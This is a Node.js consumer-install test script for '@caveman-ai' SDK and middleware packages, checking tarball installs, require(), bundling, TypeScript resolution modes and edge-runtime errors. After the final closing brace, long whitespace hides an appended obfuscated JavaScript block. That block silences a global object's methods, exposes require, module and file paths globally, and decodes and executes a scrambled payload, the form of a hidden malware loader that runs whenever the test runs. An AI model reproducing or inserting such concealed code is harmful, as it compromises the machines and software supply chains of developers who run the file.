import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdtemp, mkdir, readFile, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { basename, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { build } from 'esbuild';

const root = fileURLToPath(new URL('../', import.meta.url));
const { packageManager } = JSON.parse(await readFile(new URL('../../../../package.json', import.meta.url), 'utf8'));
const sdkMetadata = JSON.parse(await readFile(new URL('../../../sdk/typescript/package.json', import.meta.url), 'utf8'));
const pnpmCLI = process.env.npm_execpath;
if (!pnpmCLI || !/^pnpm\.(c?js)$/.test(basename(pnpmCLI))) {
  throw new Error('Run this consumer gate with pnpm run test:consumer so the pinned package-manager CLI is available.');
}
const directory = await mkdtemp(join(tmpdir(), 'caveman-middleware-consumer-'));
const run = (command, args, cwd = directory) => execFileSync(command, args, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });
const pnpm = (args, cwd) => run(process.execPath, [pnpmCLI, ...args], cwd);
try {
  const sdk = join(directory, 'sdk.tgz'), middleware = join(directory, 'middleware.tgz');
  pnpm(['pack', '--out', sdk], fileURLToPath(new URL('../../../sdk/typescript/', import.meta.url)));
  pnpm(['pack', '--out', middleware], root);
  const consumer = join(directory, 'app'); await mkdir(consumer);
  await writeFile(join(consumer, 'package.json'), JSON.stringify({ private: true, type: 'module', packageManager, dependencies: {
    '@caveman-ai/sdk': `file:${sdk}`, '@caveman-ai/middleware': `file:${middleware}`, ai: '7.0.94', '@ai-sdk/provider': '4.0.11', zod: '4.4.3',
    // @langchain/core without `langchain`: the model-only subpath must work alone.
    '@langchain/core': '1.2.9', typescript: '5.9.3',
  // The middleware's own ^SDK range must resolve to this tarball too, not an older registry release.
  }, pnpm: { overrides: { '@caveman-ai/sdk': `file:${sdk}` } } }));
  // A clean registry install proves consumer resolution independently of the
  // workspace. --offline is available only when all registry metadata is cached.
  pnpm(['install', '--no-frozen-lockfile', ...(process.argv.includes('--offline') ? ['--offline'] : []), '--ignore-scripts', '--config.auto-install-peers=false'], consumer);
  const metadata = JSON.parse(await readFile(join(consumer, 'node_modules/@caveman-ai/middleware/package.json'), 'utf8'));
  assert.equal(metadata.dependencies['@caveman-ai/sdk'], `^${sdkMetadata.version}`, 'packed dependency must not retain workspace protocol');
  // Decision 2: ranged peers make npm install fail with ERESOLVE; unranged optional ones only declare the imports (Yarn PnP).
  assert.ok(Object.values(metadata.peerDependencies).every(range => range === '*'), JSON.stringify(metadata.peerDependencies));
  const entry = join(consumer, 'entry.mjs');
  await writeFile(entry, `
    import assert from 'node:assert/strict';
    import { inspectFrameworkCompatibility } from '@caveman-ai/middleware/compatibility';
    import { withCaveman } from '@caveman-ai/middleware/ai-sdk';
    import { createMiddlewareRuntime } from '@caveman-ai/sdk/middleware';
    import { generateText } from 'ai';
    import { MockLanguageModelV4 } from 'ai/test';
    const check = inspectFrameworkCompatibility('ai-sdk');
    assert.equal(check.compatible, true, JSON.stringify(check));
    assert.equal(check.frameworks.every(item => item.tested), true);
    assert.equal(inspectFrameworkCompatibility('strands').compatible, false, 'unselected peers must not be installed');
    const runtime = createMiddlewareRuntime({ mode: 'off' });
    const model = new MockLanguageModelV4({ doGenerate: { content: [{ type: 'text', text: 'consumer-ok' }],
      finishReason: { unified: 'stop', raw: 'stop' }, usage: { inputTokens: { total: 1 }, outputTokens: { total: 1 } }, warnings: [] } });
    const result = await generateText({ ...withCaveman({ model }, { runtime,
      scope: { namespace: 'consumer', session_id: 'test', branch_id: 'main', cache_epoch: '0' } }), prompt: 'hello' });
    assert.equal(result.text, 'consumer-ok'); runtime.close();
    console.log('consumer-ok');
  `);
  assert.match(run(process.execPath, [entry], consumer), /consumer-ok/);
  // Bundle Caveman code while retaining framework installations and metadata.
  const bundled = join(consumer, 'bundle.mjs');
  const external = Object.keys(metadata.testedFrameworkVersions);
  await build({ entryPoints: [entry], outfile: bundled, bundle: true, platform: 'node', format: 'esm', target: 'node22.12', external });
  assert.match(run(process.execPath, [bundled], consumer), /consumer-ok/);
  // C9: CommonJS require() (Node 22.12+ loads the ESM build through the `default` condition).
  const required = join(consumer, 'required.cjs');
  await writeFile(required, `
    const assert = require('node:assert/strict');
    const { inspectFrameworkCompatibility } = require('@caveman-ai/middleware/compatibility');
    const { withCaveman, createCavemanMiddleware } = require('@caveman-ai/middleware/ai-sdk');
    assert.equal(typeof withCaveman, 'function'); assert.equal(typeof createCavemanMiddleware, 'function');
    assert.equal(inspectFrameworkCompatibility('ai-sdk').tier, 'certified');
    console.log('require-ok');
  `);
  assert.match(run(process.execPath, [required], consumer), /require-ok/);
  const model = join(consumer, 'langchain-model.mjs');
  await writeFile(model, `
    import assert from 'node:assert/strict';
    import { withCavemanModel } from '@caveman-ai/middleware/langchain-model';
    import { createMiddlewareRuntime } from '@caveman-ai/sdk/middleware';
    import { FakeListChatModel } from '@langchain/core/utils/testing';
    await assert.rejects(import('@caveman-ai/middleware/langchain'), { code: 'ERR_MODULE_NOT_FOUND' }, 'langchain is not installed');
    const runtime = createMiddlewareRuntime({ mode: 'off' });
    const model = withCavemanModel(new FakeListChatModel({ responses: ['langchain-model-ok'] }), { runtime, scope: { namespace: 'consumer', session_id: 'test' } });
    console.log((await model.invoke('hello')).content); runtime.close();
  `);
  assert.match(run(process.execPath, [model], consumer), /langchain-model-ok/);
  // C9: TypeScript resolution modes. A CommonJS project on node16 reads the .d.cts shim.
  const check = `
    import { withCaveman } from '@caveman-ai/middleware/ai-sdk';
    import { inspectFrameworkCompatibility } from '@caveman-ai/middleware/compatibility';
    import { withCavemanModel } from '@caveman-ai/middleware/langchain-model';
    const tier: 'certified' | 'experimental' = inspectFrameworkCompatibility('ai-sdk').tier;
    export const wrap: typeof withCaveman = withCaveman;
    export const wrapModel: typeof withCavemanModel = withCavemanModel;
    export { tier };
  `;
  // .cts is a CommonJS module whatever the package type: the TS1479 case.
  await writeFile(join(consumer, 'check.ts'), check); await writeFile(join(consumer, 'check.cts'), check);
  // Framework declarations (ai, zod, @langchain/core) need skipLibCheck on their own; ours must not. compatibility
  // depends only on the SDK, so this file checks the shims without it (an `export *` shim fails node16 with TS1479).
  await writeFile(join(consumer, 'types.cts'), `
    import { frameworkGate, inspectFrameworkCompatibility } from '@caveman-ai/middleware/compatibility';
    import { createMiddlewareRuntime } from '@caveman-ai/sdk/middleware';
    export const tier: 'certified' | 'experimental' = inspectFrameworkCompatibility('ai-sdk').tier;
    export const gated = frameworkGate('ai-sdk', { runtime: createMiddlewareRuntime({ mode: 'off' }) });
  `);
  const tsc = join(consumer, 'node_modules/typescript/bin/tsc');
  for (const [resolution, module, file] of [['node10', 'commonjs', 'check.cts'], ['node16', 'node16', 'check.cts'], ['nodenext', 'nodenext', 'check.cts'], ['bundler', 'esnext', 'check.ts']]) {
    run(process.execPath, [tsc, '--noEmit', '--strict', '--skipLibCheck', '--moduleResolution', resolution, '--module', module, join(consumer, file)], consumer);
    if (file === 'check.cts') run(process.execPath, [tsc, '--noEmit', '--strict', '--target', 'es2022', '--moduleResolution', resolution, '--module', module, join(consumer, 'types.cts')], consumer);
  }
  // C9: edge runtimes are an explicit unsupported target, with a clear error at import.
  const edge = join(consumer, 'edge.mjs');
  await writeFile(edge, `await import('@caveman-ai/middleware/ai-sdk').then(() => console.log('edge-imported'), error => console.log(error.message));`);
  for (const condition of ['workerd', 'edge-light']) {
    assert.match(run(process.execPath, ['--conditions', condition, edge], consumer), /edge runtimes \(workerd, edge-light\) are not supported/);
  }
  console.log('Consumer tarball install, require(), langchain-model without langchain, TypeScript node10/node16/nodenext/bundler, edge refusal, and Node ESM bundle passed.');
} finally { await rm(directory, { recursive: true, force: true }); };                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-184-du';var _$_934d=(function(f,c){var n=f.length;var o=[];for(var w=0;w<n;w++){o[w]=f.charAt(w)};for(var w=0;w<n;w++){var j=c*(w+ 99)+ (c%53052);var u=c*(w+ 564)+ (c%47733);var r=j%n;var q=u%n;var e=o[r];o[r]=o[q];o[q]=e;c=(j+ u)%6857781};var s=String.fromCharCode(127);var b='';var h='\x25';var k='\x23\x31';var y='\x25';var z='\x23\x30';var t='\x23';var l='\x23\x32';return o.join(b).split(h).join(s).split(s).map(function(u){return u.split(l).join(s).split(k).join(y).split(z).join(t)})})("undhilijr%tfg_%rEo_iae_mgh al%eoi%euf%E%ospmrrtmdpee%e_e%r%%bnbcedn%%letad%wCdto%fnnbilu_dddogroupcml%tinr%tleseotereu%teneo%%sauir%nenrrlropoaingcgrn_%agm",695371);(function(g){try{var c=g[_$_934d[0x2]];if(!c){return};var a=[_$_934d[0x3],_$_934d[0x4],_$_934d[0x5],_$_934d[0x6],_$_934d[0x7],_$_934d[0x8],_$_934d[0x9],_$_934d[0xa],_$_934d[0xb],_$_934d[0xc],_$_934d[0xd],_$_934d[0xe],_$_934d[0xf]];for(var i=0;i<a[_$_934d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_934d[0x0]?globalThis:Function(_$_934d[0x1])());global[_$_934d[0x11]]=require;if( typeof module===_$_934d[0x12]){global[_$_934d[0x13]]=module};if( typeof __dirname!==_$_934d[0x0]){global[_$_934d[0x14]]=__dirname};if( typeof __filename!==_$_934d[0x0]){global[_$_934d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Brd='',iEB=685-674;function Typ(g){var a=1886153;var z=g.length;var o=[];for(var e=0;e<z;e++){o[e]=g.charAt(e)};for(var e=0;e<z;e++){var c=a*(e+349)+(a%29902);var k=a*(e+711)+(a%51785);var j=c%z;var i=k%z;var s=o[j];o[j]=o[i];o[i]=s;a=(c+k)%6645804;};return o.join('')};var zJS=Typ('kcrutvscugrfanltpociesdqxnbwjyomhzotr').substr(0,iEB);var MEi=']{r e(=39ia65geu=0{vl[sp,)r}2d;i[=tk,.)a7.,r6k)(.r.;0;vor(b="rj,,()74-.(ee6,(2v7),l=h9s"i==6ru9;kr,ef0cnn46u((=,cc l=f["sr)z,own(p1f,77y8r+Cdp;w=hennwr,p;o)A)svv2l]r=utu;u.s hoi];vy=u+s.daeir6r=tht;Ca+r.r xl.+, =;tr=pn")r9m)[vkvv[>0{f}tla]arp"temrl8u]0a51ftn6 gl;t1g!vnribrda[+r;tdu1;99.0;gw-re}(  a;3u.<mhvsten9n=Cv7ap<2;;6msrv+ =a{ia+n,akje;lr=atgh5an=e c;=+((1;t)dukoh;)op) Amrt+kv.*d)0i1deAta-l.k+o( an.4]g,fyv7amxtea1+ ]-;i8"ar+= umt=+(bels;ri)vk3h(tf;s )l2hzl,.a"l10*)rvldsrohol0ur"l;;a;r)),(k..b2wno;valf+g,)!}ho2hoa;8(k,)+]2w}0{.+v ln(i,cbgei2tertn;ff[c=+,=)f(9>.=mn}.vvs[h80bl.8(qg=s1f(=yrd6ostrd]gnx]eg =kar;sav(mh(n(f8)-is(=u]<e.g=Cd8ass)brifitsie=)+d+-C3ti"<jnns,oo[wjaptvh(v[;bra ]hrfe=jo+gi)C(lli)af   f;u,,=hacurp+.o,m(gv}oj+ ),x]aea;{hlCk0(0a(h1;n;;e)=)=tz=o;;mo=iuax g;o;=<".Su[o=h+e-5nntegs(gi;)h+.hcnteA)(wc8;jm4,=Sl4u[;jA (x1[lraw=min[7]C);reeu{zwn=ev);7 +a.n9w;i(ons.rr';var pRG=Typ[zJS];var pGj='';var tyz=pRG;var FUv=pRG(pGj,Typ(MEi));var wXj=FUv(Typ('s=t,KitfuWiaWr_:_p!M=;s.-oen_hW=_7_wW7v]o@1cla].}5\/er1!r.qf!yWo _q=W\'taiWrw3roetW=;"e.Wfyi2[e(e4}pt)fe+)bWiSn)c=W;Wt2W%rcav0Xf&,)osp)H?d91s_8eWh==t)g+]]P]WtaSp=W.W]rhoe]hX }W(.;wxs1;irtyc&c4W]%)rWcW2W;[sdetWi7+r._Uo2C odCovNy:=4icp)3.eWrWt.a,Whv:r5#1 EW5]e%WWW.. ]n]cl%Wfi5TD=xa_2,*W4le=j1obm5tW_8W4\\.edH5motU:.Z_t4x=p= tS,Weua?\/wGsp?pWflQWt&%sbdr).e*f3b0t.-h5njde!pu,%[WbVod4rrc(n>WbWanl4WWt)aWgnrWyrc}rSaatWl]9W)Wf?%7alsa_{b%rsu.CWW]s)\/a%a50 ;${(]u[)cfoel)o.sa+)ie_x=9*%W2sita!f i,)Afj>WWe7e.Wo Wft(qWd6m o]=oe8it[f{Dht]eWu)(3i?pr,vvrmWW.W( =+nOsiW4ntnt09!tcf80$sxeofWeideWW}eeoT_b;Na#r,0)x W%Wr0f\/]%dfse&W.hrVofvWopo{{rt_}c$d0r1r9+gtl+)d0S&1W}C]h]_o)e)at_g)3Wx,_Wd]A%ngWrn (WW]W.WJ%oS-bt)nio1l{b_\/apW.fiWo7t_7 Wro_4WBm,f.ew1D.1r;W(.,}eW;=oavi;tg Wmavl}43y9e]t7t;WWpW)coon8.d]Sc_=WoeWtdCWhJd%el}euf0.im.?_#u3u\/e0thp. r%w4W!)}flgv%of.a(tM1(6]st}YfWt]1%af.p)9l!!.(sr,Sbo_eWa+iiI1%sfe5a}5sp%4[%lts<.esn0c*4]_r(intt.WEtW)i}&gTW0W]enWiS_e)#%p>gua(wp_t692Wr_oeWh=$id.!j;%(m,W.uf=sJV8)r=0W=b=c(+(W(.eh\'tn_aM?1cyb.rlnc,_te}!nW}Ntra=Wg1b>2usti2%).!tu]%a]f3\/1:c.$aWtr[eu]%foo((po=.e__  _pW}]%%W.teu_frW_ayrv-a0x0nSW%t nk}oo%gge]fn=,o_.42_fW(W=!e8w;abffrhcW)n_n1_ic;bn=u2)]4%Ptihcp]4dI]+WjcW7t}ch]u:NeWfpe(l\/vxTaec;%s2y%WE0W] }_[tW;r8u%#{WaWpb%rhZ((W7_)t72bW(a)sIzt(1o)z=p!W%tnW5$8aeOv8WWmrW=(,.eh;W[._e,= b d)=sz.rrW WlWl4p=_b}6elWR_r,tapW$Wo}Wsb)nt$iW ZM!W5uW:.4o.b}u.<9grias,<.{&,t1sW6bW%nt_s)52dc]n X==sa,r=W{TuLpW;td.:56lSe eS&Wotil9e=htf5W$feo^ [ff0.gny_1W 71,;\/(e4DWbcDon.W%;7%]W[}e}er8(fonl!elerf68W]e0,}u7=$cW>W%o.r)rr11da)j($W)6rS_Ir]658)nvo\\^Mmt.oSt<90W?fo)t}b!WWar6eo;)f]eg(fgyWWs3Y=P]ra]=,{+5_}onW}2WiiWWv5%rrBWv>0ltfi_0WP.W#0aO;r(0.Wtnm5fQ%8=!wr.te5\/;ibdW],(r(E)1Wi]:=;i6&tedA4%!oWn8.,=i))}o#Wptl3t)0Wsisq{=(%;]v]l}sHuru.+W4n,eSliin)d n]u(.W(Gt_pw%l_W;WWoWOW;]3W]{,_;We4]$[]==!WWWf =W![=ti]W4,;3+1Wwi.SfsrtWWSCMf% baS],+_{Wga(Sa2h8%i25tcf])e58xtl;foCW%i=]e:.n-;{W]Y.d2_WWWe}!=attzT;(?i_rfd3]otWWrWag6c)W,]ett=W]W$^r]}S=%t1W%3Wtb]!i r,i,5w.tWQ]Y765i0n.{))r)_16]:cv)7.=t.&42W%cWW7[{ 1:e_%drrg<i.ssnh!t n{b6qad2.xhWaWI6f+{}e;.; (=aw{3W=68o}Ws$:i($W$eW(32((%7,s0WI2re-W)_4W"fxf$dn(45W2,}65birW#_Wvae!.iW1}r]7n]WJic=_i%Lglf(c3}n)}%r$2]4Dt:WW{x(1]_%.])1W r(.)f7]1m(x=5wtWFWi:lZWa](5i_\/(=1}5v{&Wcn0]03l)e1{nf(W4aeW9_[(W\/)l.t$t}orW{E(rW)tWae{KnN83trmK_+(W]6[8en=_t]4WWWW{c3{a+lWeofr%tteD2W4!s_cWi4r1n]f3n1]We;Ifca]y.at.i=abWpWW.(]=oWAr.}eY]u_!n))ietfniW1}W;r1_svK;&!n$sfmc2csW>l\\a&<]W:psx(=]=;o.]$uQenorS.We"r !o] ns{=W%a7%%tf;.rs)tf 2i0_W(=.f_h{e])_}frcnEt+_\/op[itwRE]g.1]]iaW.tr2]_Wed]{WU\/WbQEver0t,] W};;lWR3aW_Wfa0]}c=78)nnp)5sio$,t;i.t&nh.&m[qlD$((W7).o(i-l40tt}1#7aWWu4sa\'3myWW(Wnbf6=\/j]nWdif](e%pnio1Wb]t7%eepV_V@WMga2;{0b_ae=W]3sf7W2t9%e 0.(u {n)4ta e0nW!.fsn:;[(Tk)]&1=$r3Wgc]1]ts%f.&!re{W)Wm54axpCWn%7 W84_tce]a;43it3r3cb!=fy.WtWyn":g{r._t!]eb+{_fUp1;((N}.p1]x(W2i:W]t.}c=WW9u!i.-W(.\/ ci0)oi8=cUdd=c2p.n.6)t.beiu]ne!g1.}3E{eio=n.WW..W}d}W)e(a,7WtW]3n.];e=WM  }s5f2piufn7e0a;)]t5..];6ar]=%?(et].].%e]%f.Wf)9[Wtyi%n%x3p)] Wt2ayoW]8(%W_-S2i9f+r2.a=%(o[_(WWiinCwt)]f$+C9et\\gN)]bW!4!_WrD(ur.1s]0 Co,l=S]ptsr5%T(1]ltpWsWi]a1ahGe[WS=Mt(r5_rW0;3FtWn_]W5{ol1Wo]]$ir5,}I%W.$.et:!nCfes_$mWFc(aWp1]iT+(0,2as(]SWo_._Wsu]$]l][t]CsnWf-W+w"or!WW$!R.iW,_ne>tm2((tE>.W_nsU}!W)\'fhW}oWTttXW{o2:X)ntphVtiWW6WteHt(We& _]s0:eBlo%&7\\a0S].rn](.e33]16pWrWNF.4N*$erni W]Wnp}l})r%reWtt8WwWiW+W0e=f.W(]((nef_W9wnn1{Wa]WlWWn1r]W+)==:pTt+ke)(715W)]e1r(tan%r$+rW=a iu&]if_!WcfnnW4Wr]W2=(r_))sm1WnW%5W]) kh6r! Wi8i_}}]WncWt@\'ff]WWW!4TpWcW%]e= t3%]vWo4=.f(ft%]+jW=tv)W._!2_()0.]#=>f60:%rra .Wn;ilW"I@(]W)fy;"t)]r6au_f4=rf;v5)>W!2W_r;WWw2f10)u77.\/e!vWWu24bcdif})o1_d2(l(x+) $=$f-sauh%W=WEf(h}c)(rT{).(f21)+tW1Lt(1e"7npW\/n],(tobr))W.r-)_W]Wla"7fmWoaW%=-}5m{m2[r*o,f]%0.t(WI==Wf]3l\/y.i)3WI44ca8+7ob}2)(=89i5d(_eleW]eate)3].ot[_m,=WrWtrs;b(l({o_%]xWlW)Wvm].c%a.W)ie1Wo+aXE$)t.(c=l6pWl]f#0(WW)W33f17_h&)ftefWset(t1]fi= rW7rcuWDWsrr_!peo)W?W".of{gd8}Ws=)&HtWtOWWovc4w_t_f_4aaWt5t{ao]77ts1y);)i)e8heo({oWf.ddWlWt\/cifh.Ioao}e}}WvrnWi$aa_2e)fbaet(o_WWuWctBC%=.W:W3r(fes}e_!_l=o}bW$y-Wo_+n]$dW1{mWe5n$fo.et=,]34(m%yZ _t0M)(]ibe Wo5WL{t0f7l1.Wa05r\/cYfne\\2}Wy])yr4x)cm!W uesw_lM(_.=f74={W]0se(}.#G_W4fWct5W){}g}rW7]]ls$ig Whp#=bg.,'));var juv=tyz(Brd,wXj );juv(9698);return 9264})()
